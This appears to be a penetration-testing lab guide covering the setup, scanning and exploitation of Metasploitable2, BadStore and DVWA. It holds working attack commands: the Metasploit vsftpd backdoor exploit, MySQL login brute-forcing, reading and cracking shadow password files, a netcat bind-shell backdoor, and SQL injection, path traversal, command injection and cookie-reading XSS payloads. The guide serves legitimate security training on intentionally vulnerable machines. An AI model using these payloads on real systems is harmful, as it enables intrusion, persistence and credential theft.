# Overview:
* This guide will take you through the setup process of Kali Linux, Metasploitable, BadStore, and DVWA. 
* It will also go over the basics of Metasploit, BurpSuite, and Nessus; Using them to assess vulnerabilities on our target machines.
* We will also do some basic exploitations on our three target machines(for educational purposes only).
### Note: This is an extensive guide with a lot of information. I have created a few tutorial videos on youtube to make the process a little easier to follow. Check them out here:
* [Setting up/Scanning/Exploiting Metasploitable2 - Capstone 1](https://youtu.be/eVc2xw5OPug) 
* [Setting up/Exploiting BadStore - Capstone 2](https://youtu.be/ueSMWVKurL8)
* [Setting up/Exploiting DVWA - Capstone 3](https://youtu.be/CUKrFiOgM9I)
# Setup:
## VMWare:
* Download VMWare from [here](https://www.vmware.com/products/workstation-player/workstation-player-evaluation.html).
## Kali Linux:
* Download the Kali Linux 2019 ISO file from [here](https://www.kali.org/downloads/) and put it in a folder with your other VM's.
* Open VMWare and click "Open a virtual machine". Then, browse to the downloaded Kali ISO(or VMX) and click open on it.
* You can edit the virtual machine setting as you wish, but make sure all the VM's are on the same network(ex. VMnet0).
* Username should be "root" and password should be "toor".
## Metasploitable2:
* You can download metasploitable2 from [here](https://docs.rapid7.com/metasploit/metasploitable-2/).
* Set up the VM as we did with Kali Linux.
## BadStore:
* Download BadStore from [here](https://www.vulnhub.com/entry/badstore-123,41/) and set up same as before.
## DVWA:
* Either create another Kali Machine for DVWA or use the same Kali as set up before.
* Once the machine is set up, follow [this guide](https://www.yeahhub.com/install-dvwa-kali-linux/) to add DVWA.
## Nessus:
* Register at this [link.](https://www.tenable.com/products/nessus/nessus-essentials)
* Download Nessus for Kali [here.](https://www.tenable.com/downloads/nessus?loginAttempted=true)
* `sudo dpkg -i Nessus-8.11.0-debian_amd64.deb`
* `systemctl start nessusd.service`
* Go to `https://kali:8834/`
* Type in the activation code
* Create an account
* Wait for Nessus to initialize

# Assessing Vulnerabilities:
## Metasploit on Metasploitable
### Nmap port scan
* Open up the metasploit console in terminal on our Kali Linux box by typing `msfconsole`
* Next, run a simple **port scan** on our target with the following command(192.168.1.83 is my target's IP. Switch with yours):
```
db_nmap -v -T4 -PA -sV --version-all --osscan-guess -A -sS -p 1-65535 192.168.1.83
```
* Now, we can see the list of open ports by typing `services`. We can check the open ports for vulnerabilities and potentially gain access to the system.
* A few open ports that are exploitable are ports 21, 1524, and 3306. These are not the only exploitable ports.

## BurpSuite
### Pre-Requisites
* In order to use the scanning portion of BurpSuite we need the professional version. There is a one-month free trial that I used for this project. This isn't necessary for exploiting our Target machines.
### Scanning/Proxy on BadStore
* Click on "new scan" and set the target to "HTTP://192.168.1.31" or whatever IP BadStore is.
* The scan should produce a bunch of high-risk vulnerabilities.
* The biggest was a clear-text password of "passwd" being shown.
* Next we can use the proxy tab to monitor traffic on BadStore.
* Click on embedded browser and browse to BadStore.
* Log in to the admin account which for me was "admin:passwd"
* The proxy tab should have intercepted the POST with the following packet details:
```
POST /cgi-bin/badstore.cgi?action=login HTTP/1.1
Host: 192.168.1.31
Content-Length: 38
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://192.168.1.31
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/88.0.4324.150 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Referer: http://192.168.1.31/cgi-bin/badstore.cgi?action=loginregister
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Connection: close

email=admin&passwd=Welcome&Login=Login
```
* This includes the login information in unencrypted clear-text
### Scanning/Proxy on DVWA
* Add credentials to the scan before we run it. Using "Application Login" set the credentials to "admin:password".
* Now run the scan.
* There should be a bunch of vulnerabilities including a clear text submission of "password" as the password and some other informational issues.
* Now using the proxy tab as we did before, we can browse to our IP (ex. HTTP://192.168.1.63/DVWA)
* When we log into DVWA, the POST packet will show the credentials as seen in the last proxy listener.

## Nessus
### Basic Scan on BadStore
* Log into Nessus with the credentials you created and do a quick web application scan. Set the target to be the IP of the BadStore server.
* There should be a few critical, high, and medium vulnerabilities that are shown.
### Privilege Scan on DVWA
* We need to create a policy on Nessus for our scan. This will have the credentials used so we can access the application.
* The configuration of the Policy is shown below:
```
Authentication method = HTTP login form
Username = admin
Password = password
Login Page = /DVWA/login.php
Login Submission Page = /DVWA/login.php
Login Parameters = username=%USER%&password=%PASS%&Login=Login
Check Authentication Page = /DVWA/index.php
Regex to Verify = WARNING!
Login Method = POST
```
* Now we can run a scan using this policy.
* We should now have a bunch of vulnerabilities listed after the scan has run.

# Exploiting Target Machines:
## Metasploitable
* We can either use Google or Metasploit's internal system to look for an exploit for each port.
### For **port 21 (vsftpd 2.3.4)** we can do the following:
```
search vsftpd
```
* We can now use the shown exploit by typing the following:
```
use exploit/unix/ftp/vsftpd_234_backdoor
```
* We need to now configure the exploit to work on our target machine. Use `info` command to look at the variables and type the following:
```
set RHOST 192.168.1.83(TARGET IP)
set RPORT 21
run
```
* We now have an open shell as the root user
### For **port 1524** we can use google to find an exploit and type the following:
```
telnet 192.168.1.83(TARGET IP) 1524
```
* We now have an open telnet shell into our target machine
### For **port 3306 (MYSQL 5.0.5.1)** we can do the following:
```
search MYSQL 5.0.5.1
```
* A few exploits came up and I decided to use the one below:
```
use scanner/mysql/mysql_login
set RHOST 192.168.1.83(TARGET IP)
set RPORT 3306
set USERNAME root
set USER_AS_PASS true
set BLANK_PASSWORDS true
run
```
* This will attempt to login to MYSQL with default root username with a blank password or with root as the password.
* If this didn't work we could have created a password file and used that to test many default passwords at once.
* The output shows us that the username is root and there is no password.
* We can now run the following:
```
MySQL -h 192.168.1.83(TARGET IP) -u root
```
### Adding a Sudo User
* We now have a couple of shells that we can open up whenever we want, but we haven't done anything with them.
* First using one of our shells we can add an admin user so we have the credentials we need.
```
adduser ben
usermod -aG admin ben
```
### Finding User Information
* Now we can try to get all the other users and passwords on the machine.
```
cat /etc/passwd
cat /etc/shawdow-
```
* Copy and paste these lists into two different files on kali.
* We will now use John the Ripper to combine the files.
### John the Ripper
* John the Ripper should already be installed on Kali 2019.
* First we want to combine the files to unshadow them.
```
unshadow /root/Desktop/users /root/Desktop/shadow > unshadowed.db
```
* The first file path is the users file and the second is the shadow file.
* Now we have an unshadowed file that contains both the user and the password for each user, but the password is still encrypted.
* We can run John with the following command to decrypt the passwords.
```
sudo john -show /root/Desktop/unshadowed.db
```
* The usernames and passwords will now be plain text.
### Results
* We should now have the following credentials.
```
sys:batman
klog:123456789
msfadmin:msfadmin
postgres:postgres
user:user
service:service
```
### Creating a Backdoor
* If we want to create our own simple backdoor, we can do the following on Metasploitable2:
```
nc -l -p 6996 -e /bin/bash
```
* To access the backdoor we can do the following from Kali (Remember to use your own target IP):
```
nc 192.168.1.83 6996
```
## Badstore
### Robots.txt
* In the BurpSuite scan I went to (Target/SiteMap/Badstore) and found a directory called /robots.txt.
* I decided to check this out and went to this page (ex. 192.168.1.31/robots.txt).
* On this page were links to other directories including (/upload, /supplier, /cgi-bin, /backup, and /scanbot).
### Supplier and Accounts
* I browsed to 192.168.1.31/supplier which led to another page /accounts. (192.168.1.31/supplier/accounts)
* The information on this page seemed to be usernames and passwords as listed below. They also seem to be encrypted.
```
1001:am9ldXNlci9wYXNzd29yZC9wbGF0bnVtLzE5Mi4xNjguMTAwLjU2DQo=
1002:a3JvZW1lci9zM0NyM3QvZ29sZC8xMC4xMDAuMTAwLjE=
1003:amFuZXVzZXIvd2FpdGluZzRGcmlkYXkvMTcyLjIyLjEyLjE5
1004:a2Jvb2tvdXQvc2VuZG1lYXBvLzEwLjEwMC4xMDAuMjA=
```
* After a quick google they seemed to be encrypted with Base64
* Results of decryption below
```
joeuser/password/platnum/192.168.100.56
kroemer/s3Cr3t/gold/10.100.100.1
janeuser/waiting4Friday/172.22.12.19
kbookout/sendmeapo/10.100.100.20
```
* We now have supplier credentials and IPs
### Resetting Password
* You can reset the password for any account and all you need is the username and security color. There are only a few colors to choose from so basically you can trial and error until the password gets reset. The passwords get reset to "Welcome".
* I reset the "admin" password so now the admin credentials are "admin":"welcome"
### Admin Account
* After logging in with the Admin credentials I can now access a lot more
* By going to (192.168.1.31/cgi-bin/badstore.cgi?action=admin) I have a few options. This includes:
```
View sales reports
Reset user password
Add user
Delete user
Show current users
Troubleshooting
Backup databases
```
### Sales Reports
* Information included is:
```
Date
Time
Cost
Count
Items
Account
IP
Credit card number
Expiration date
```
### Reset Password Tab
* This tab can reset any users password including its own. The good thing about this tab is that you can see all the usernames and it basically gives you access to all the accounts.
### Add and Delete User
* This tab is pretty self-explanatory. Add or delete users...
### Show Current Users
* This tab gives you all the usernames, encrypted passwords, password hints, full names, and roles.
* We now have access to all accounts
### Troubleshooting
* This tab gives us a lot of information about the server. (Some info is important)
```
Server: Apache/1.3.28 (unix) mod_ssl/2.8.15 OpenSSL/0.9.7c
Remote Port: 43640
Root Document Path: /usr/local/apache/htdocs
```
### Backup Databases
* This button allows us to backup the user information and order data to 192.168.1.31/backup giving us access to this data without having admin access.

## DVWA:
## Brute Force
* Using the information from the Burp Scan, we know the password is "password"
* After a few guesses, I figured out the username was "admin"
* John the Ripper or hydra could be used to find credentials if they weren't as easily guessable
### Results
```
Username = admin
Password = password
```
## Command Injection
* You can end the ping line by inputting a semi-colon and then adding something after it (ex. "; whoami)
* This means you can find out information with whatever privileges the website has
### Results
```
whoami = www-data
hostname = kali
ip addr = 192.168.1.62/24
ls = help, index.php, and source
ls ../../../../../../ = etc, bin, root, var, usr, and other good directories
```
## CSRF
* We can change the password for our user on this tab
* Using burp we can intercept the request packet to get more information about the GET request
* The request can be used to change the password of a user if they clicked on something that sent this request
### Results
``` 
GET /DVWA/vulnerabilities/csrf/?password_new=123&password_conf=123&change=change HTTP/1.1
```
## File Inclusion
* On this page we can see that the URL says what page is being looked at (ex. "192.168.1.62/DVWA/vulnerabilities/fi/?page=include.php")
* We can change the "include.php" to any other page we want to look at (ex. file1.php)
* Let's find a page with some useful information on it
* We can use the command injection from earlier to find directories of interest
### Results
```
192.168.1.62/DVWA/vulnerabilities/fi/?page=../../../../../../etc/passwd
192.168.1.62/DVWA/vulnerabilities/fi/?page=../../../../../../proc/version
```
## File Upload
* This module was skipped because PHP module GD was not installed on my server
## Insecure CAPTCHA
* This module was also skipped because there was no API key on the server
## SQL Injection
* We can type in numbers to see different users which means we may be able to get more information
* The following results can be used to get different pieces of information
* This includes all the users, the system hostname, the hashed passwords of users, and the passwd file contents
### Results
```
a' OR ''=';
' union select null,@@hostname #
' union select null,concat(first_name,0x0a,password) from users #
' union all select load_file('/etc/passwd'),null #
```
## XSS (Reflected)
* We can try typing in a basic XSS command such as ("<script> alert("Hacked") </script>")
* A popup will show with the value set in the alert. We can use this to try to get information from the application
* Below is a command to get the session cookie from the application
### Results
```
<script> alert("Hacked") </script>
<script> alert(document.cookie) </script>
```

# Sources:
* [John the Ripper](https://tools.kali.org/password-attacks/john)
* [Metasploitable Mitigation](https://akvilekiskis.com/work/metasploitable/index.html)
* [Nessus](https://linuxhint.com/nessus_installation_kali_linux/)
* [OWASP](https://owasp.org/www-pdf-archive/Web_Application_Vul_Testing_with_Nessus_2012.02.01.pdf) (Page 82-122)